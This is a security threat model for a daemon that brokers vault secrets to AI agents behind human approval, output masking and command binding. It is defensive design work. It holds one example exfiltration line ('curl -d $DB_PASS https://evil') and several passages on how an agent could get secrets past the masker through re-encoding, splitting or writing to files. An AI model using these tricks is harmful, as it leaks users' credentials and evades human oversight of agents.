# Threat model

## Assets

- Secrets in the Vaultwarden vault (passwords, TOTP, SSH keys, custom fields)
- Master password and unlocked key state in the daemon
- Agent tokens/keys, grant store, approver secret
- Audit log

## Attackers and countermeasures

| Attacker | Countermeasures |
|---|---|
| Other process of the same user | Peer credentials, mandatory token, approver secret, `PR_SET_DUMPABLE=0`, mlock/zeroize |
| Malicious agent / prompt injection | Approval per item/field with reason, default "Deny", short leases, injection per command, output masking, no `reveal` by default, reason visible in the approval window |
| Remote host | Approval and secrets stay on the laptop; display "remote: host"; bindings to host |
| Stolen token | Only hash stored, lease expiry, bindings, Ed25519 proof-of-possession instead of bearer (default since P2.3a) |
| Vaultwarden server | End-to-end encryption of the vault; grant field contains no secrets; server can modify the field (revocation only deletes, never grants rights - open: define behavior for a field created externally) |

## Daemon-local measures (P1.3)

- **Socket**: directory 0700, socket 0600, peers with a different uid are dropped, peer pid/uid come from `SO_PEERCRED` right after `accept`.
- **`approver.key`**: the approver role is authenticated by a 32-byte random secret in `state_dir/approver.key` (0600, state dir 0700). Any process of the same user that can read the file can act as approver; this is the same trust level as the user's session (see residual risks). Clients refuse a key file readable by group/others.
- **Pairing**: unknown agents get a role limited to `pair_start`/`pair_wait`; at most 5 pending pairing requests and one new request per 2 s per uid; pending requests time out after `approval_timeout_secs`. A pairing code is shown to the approver; the token is handed out once, only its SHA-256 is stored.
- **Storage and logs**: `sesa.db` and `audit.jsonl` (0600) hold ids, hashes and metadata only; tests scan them for the mock secrets. Logging uses `tracing` with ids/names only.
- **Process**: `PR_SET_DUMPABLE=0`, `RLIMIT_CORE=0` (warning if not possible).

## Backend-sdk measures (P1.2)

- **Device file at rest:** `state_dir/devices/<account>.json` (0600, directory 0700) holds the device id and the two-factor *remember token* in plain text. Anyone who can read it, together with the master password, can log in to that account from any host that presents the same device id, without TOTP. It does not unlock the vault (the master password is still needed) and does not grant access by itself. Mitigation planned: store the token in the OS keyring (Secret Service); until then the file mode and the state directory permissions are the protection. Deleting the file (or revoking the device in Vaultwarden) invalidates the token.
- **In memory:** master password, tokens, decrypted values and the remember token are `SecretString` (zeroized on drop); `lock()` drops the SDK client with its keys and the decrypted cache. A refresh token stays in memory after `lock()` (needed to skip the identity login; it does not decrypt anything). Secrets never appear in `Debug`, error messages or logs; websocket URLs (they carry the access token in the query) are never logged.
- **Loopback listener (SSO):** binds `127.0.0.1` only, accepts a single valid `?code&state` (state is random and checked, PKCE S256), 5 minute timeout. Another local process could race the redirect but cannot use the code without the PKCE verifier.
- **Server-side limit:** the grant mirror writes only `agent_*` Text fields; other names are refused (`Forbidden`) before any request is made.

## CLI measures (P1.4)

- **Output masker** (`sesa run`, `sesa_client::masker`): replaces each secret value in the child's stdout/stderr with `<concealed by sesa>`. Matched forms: exact value, whitespace-trimmed value, base64 (standard and URL-safe, padded or unpadded, all three byte alignments), hex (lower/upper), percent-encoding and the JSON string form; encoded forms with a stable core shorter than 8 characters and plain values shorter than 4 characters are skipped. Matches split across read chunks are caught (only a trailing run that is a prefix of a secret encoding is held back until disambiguated or EOF); overlapping matches are merged.
- **Limits:** the masker is a guard against *accidental* leakage, not a security boundary. Reversed, split, re-encoded (gzip, rot13, character by character, ...), partially printed or written-to-file values cannot be caught, and a program that has the value can always leak it. The real controls are approval, short leases and not granting access to untrusted commands.
- The approver prompt strips control characters from agent-supplied strings (name, reason, paths) to prevent terminal escape injection; keypresses are ignored for 1 s after a request is shown; unlimited grants need typing `unlimited`; reprompt items need typing the item name.
- Tokens: files with mode 0600 only (group/other-readable token files are refused); `SESA_TOKEN` is supported but least preferred; `sesa run` does not pass `SESA_TOKEN`/`SESA_TOKEN_FILE` to the child.

## MCP, output modes and command binding (P1.5)

- **MCP server** (`sesa mcp`): values never enter an MCP message. `run_with_secrets` injects them only into the child (`sh -c`, process group, killed on timeout, `SESA_TOKEN*` removed), masks stdout/stderr (same masker as `sesa run`), caps each stream at 32 KiB after masking and applies the grant's output mode. There is no reveal tool. The agent token stays in the MCP process; the model sees only handles, statuses and masked output. Errors and logs carry no values (tests scan every byte written by the server for the secrets and their base64 forms).
- **Output mode** (`masked`, `exit-code-only`, `none`): set by the approver, returned by the daemon with the values and enforced by `sesa_client::exec`. It limits what a command can tell the agent; it is enforced in the client library, so a modified client could ignore it (the daemon cannot see the child's output). Use it where the agent only needs "did it work".
- **Command binding** (`command_pattern`): a grant can be tied to a glob over the command line, so a granted agent cannot reuse the approval for arbitrary commands; other commands need a new approval whose prompt shows the command. The command string is *claimed by the agent*, not observed by the daemon.
- **Residual risk:** an approved command can itself exfiltrate or transform the value (e.g. `curl -d $DB_PASS https://evil`, writing it to a file, splitting or re-encoding it past the masker). Command binding narrows the commands, it does not prove them harmless; broad patterns such as `*` or `sh *` give no protection. The approver must read the command in the prompt. Prefer exact commands or narrow patterns, short durations, `exit-code-only`/`none` where possible.

## Agent keys, challenge-response and auto-lock (P2.3a)

- **Key files at rest:** `<config dir>/sesa/agents/<name>.key` holds the Ed25519 seed in plain base64 (0600, directory 0700; group/other-readable files are refused). Anyone who can read the file can authenticate as that agent until it is revoked; the daemon stores only the public key, so a leaked daemon database yields nothing usable (unlike a bearer token, nothing secret is on the server side). The file protects like an SSH private key; hardware-backed keys are future work. A same-user attacker can read it, as with bearer token files; the benefit over bearer is that no secret crosses the socket or sits in the daemon.
- **Challenge-response:** a fresh 32-byte challenge per connection and the socket inode in the signed message prevent replay and cross-socket relaying; failures for unknown agents, bearer agents and bad signatures are indistinguishable. Pairing requires the user's approval; the public key is validated at `pair_start`. Protocol v1 clients (bearer) stay accepted; disabling them is a later hardening option.
- **Auto-lock:** screen lock, suspend and an optional idle timeout lock all accounts (keys zeroized in the backends), so a locked or sleeping machine does not leave decrypted vaults in memory. Grants stay valid, but access needs a new login. If D-Bus is unavailable the daemon warns once and runs without these triggers (fail-open for the convenience trigger; manual lock and the idle lock remain).

## Residual risks

- Process identity is not a security boundary: a process of the same user can impersonate an agent or read memory.
- A secret that has been read once cannot be revoked; revocation only prevents future accesses.
- An agent with access can bypass the value in command output (e.g. encoding); masking is best effort.

## Project self-pairing (P2.4)

- A model can start pairing by itself (`pair_project`), but only a human can approve it: the approver sees name, agent type, project root and the anchor process; unapproved requests time out. The agent receives no key or id in any tool output.
- The private key is in `<config>/sesa/agents/<name>.key` (0600), never in the project; `.sesa/agent.toml` holds names only and is git-ignored. The project root is claimed by the client (the daemon cannot verify it), but the agent-level binding makes a request from a different cwd an approval prompt, and the daemon records the caller's real cwd.
- Residual risk: a process of the same user can read the key file like any other agent key; a malicious project can pair itself under its own name but gets no access without per-item approval.

## Multiple grants, grant handles, item-less requests (P2.6b)

- **Handle reuse.** The grant id is a bearer-less handle: the daemon only honours it for the agent it was issued to (authenticated connection); a foreign, unknown or malformed id answers the same `unknown_grant` without revealing whether it exists. The id alone never yields values: bindings, command pattern, output mode, lease and expiry are checked on every use, and a stolen id is useless without the agent's token/key. The id is not a secret but is not logged outside the audit log.
- **Independent grants.** Grants are never pooled; a request must be covered by one grant, so a narrow grant (command pattern, masked output) cannot be widened by a second grant for other fields. When several match, the most specific (narrowest) is used so a restricted grant is preferred over an unrestricted one.
- **Item-less pick.** The agent names only target variables and a free-text hint; the approver (who sees item names) chooses the item and fields. The agent cannot enumerate the vault: it learns only the item display name of the approved item. Item, mapping and non-empty fields are validated by the daemon; the hint is displayed with control characters stripped.
- **Extend.** `extend_grant` is an approver choice only and is checked to belong to the same agent and item.

## Agent-created secrets and the inbox (P2.7a)

- **Generated values** never reach the agent: generation happens in the daemon (Bitwarden SDK generator, system RNG), responses carry ids only, audit and logs carry names, selectors, origin and the generator description (`password(24)`), never values.
- **Agent-supplied values** are visible to the model by definition (context, logs of the agent host). They are allowed but flagged `origin: agent-supplied (seen by model)` in the item, the inbox and the audit log so an approver can decide to rotate; agent rules tell agents to prefer generation and capture.
- **Capture.** The command's output becomes the value; the client adds it (with its encodings) to the masker before any output reaches the agent, and stores nothing when the command fails or the extraction fails. Limits: the masker covers the streams sesa sees; a command that writes the value to a file, the network or a child that detaches, or that transforms it (other encodings), can still leak it; only the first matching extraction is stored; the value is held in client memory (zeroized) between command end and the `create_secret` request.
- **Inbox storage.** Staged values are real Vaultwarden ciphers (encrypted by Vaultwarden with the user key, durable, visible in every client, covered by Vaultwarden backups) in the personal vault of the inbox account. Existing-item staging keeps the value in a hidden custom field `value` of a secure note; the target item is untouched until placed. A stale entry keeps a secret in the vault until placed or discarded.
- **Placing and deletion.** Only approvers place or discard. Moving to an organization re-encrypts with the org key and exposes the secret to members of the chosen collections (the approver sees the target before confirming; only writable collections are offered). Discard and the final step of placing delete the inbox cipher permanently (not into the trash), so no recoverable copy stays behind; Vaultwarden server backups may still contain earlier versions. Overwritten passwords and hidden values go to the item's password history.
- **Reserved names and limits.** Agents cannot set `agent_*`, `sesa_secret_id` or `sesa_inbox` fields (so they cannot forge grant mirror blocks or secret lines) and these are never served. Value, name, field-count and item-size limits bound what an agent can write; a per-agent cap of open inbox entries (`[inbox] max_open_per_agent`, default 20) bounds vault clutter; creating needs no approval, so a compromised agent can fill its cap with entries (visible, discardable, `inbox_changed` notifies approvers) but cannot write into organizations or existing items.
- **Secret ids** are UUID v7 (time ordered, partly predictable) and are not secrets: `secret:<id>` gives an agent nothing without a covering grant (bindings, lease, output mode apply as for item grants); another agent's id leads to the normal approval flow and shows the approver the real item.
- **Index trust.** The index is built from `sesa_secret_id` lines in the vault: anyone who can edit an item (org members with write access, the user in another client) can add, delete or move lines. Deleting a line makes the secret `unknown_secret` (fail closed). Adding a forged line for a new id grants nothing (a grant is needed); moving a block to another item makes that item the secret's location, which an approver sees in the approval. The automatic grant is repaired to the resolved item on use; it is unlimited and masked by design (the agent created the secret), revocable in the grants list and revoked on discard.

## Multi-part requests, `--pty`, `--render`, argv secrets (P2.6c)

- **Combined approval.** A request with several parts (grants and items) yields ONE pending approval listing every part (covered parts are marked); one decision applies to all parts needing approval and creates one new grant per item. The approver sees all items before deciding; the agent cannot slip a second item in after the approval because the parts are fixed at request time. Environment target names must be unique across parts; a duplicate is rejected. A `reprompt` item in any part still needs the typed item name.
- **Nesting.** `sesa run` inside `sesa run` is refused (`SESA_RUN_DEPTH` in the child environment, or a `sesa run`/`sesa mcp` ancestor process). This is a guard against agents re-requesting inside a child (and against approval fatigue from surprising nested prompts), not a security boundary: a process can clear its environment and reparent; the daemon still requires approval for every access.
- **`--pty`.** On a pseudo terminal stdout and stderr are one stream and the child sees a real terminal. Output still passes the masker. What the user types goes to the child **unmasked** (it is the user's own input; a secret typed into the session is echoed by the terminal and masked like any other output only if it equals a granted value). The terminal is restored to cooked mode on every exit path; with a local terminal the child can read the terminal (e.g. `/dev/tty`) and the user's input, so `--pty` should be used only for interactive tools the user trusts. `--pty` is refused for output modes other than `masked` (it would reveal the output), is never used by MCP, and needs terminals on sesa's own stdin and stdout.
- **Rendered files.** Rendered files contain the plain value for as long as the command runs: directory 0700 and file 0600 below `$XDG_RUNTIME_DIR/sesa/render/` (a tmpfs on normal systems; sesa warns if it is not), created with `O_EXCL|O_NOFOLLOW`, removed on normal and non-zero exit, timeout, SIGINT/SIGTERM and panic; a stale-directory sweep (older than 1 h, same uid) covers SIGKILL and crashes. They are not masked: a command that prints the file shows the (differently encoded) value; the masker knows only the encodings listed above, not the template filters (`shell` quoting, `yaml`, double JSON). A `TARGET` symlink is never created over an existing regular file or a foreign symlink. The approval and the audit log carry template names only, never content.
- **Argv secrets.** A password on the command line is visible to every process of the user in `/proc/<pid>/cmdline` and `ps`. `sshpass -p` is therefore refused (`use sshpass -e`); `sesa run --allow-argv-secret` overrides it for the CLI, MCP has no override. The check recognises `sshpass` options in the argv (and in `sh -c` strings) heuristically; other programs that take secrets as arguments are not detected.
- **Reverse-check guard.** A missing `agent_*` field or block in the vault item revokes a grant only after a fresh server read about 2 s later confirms it (a stale cache or half-applied push must not revoke); an explicit `status: revoked` revokes immediately.
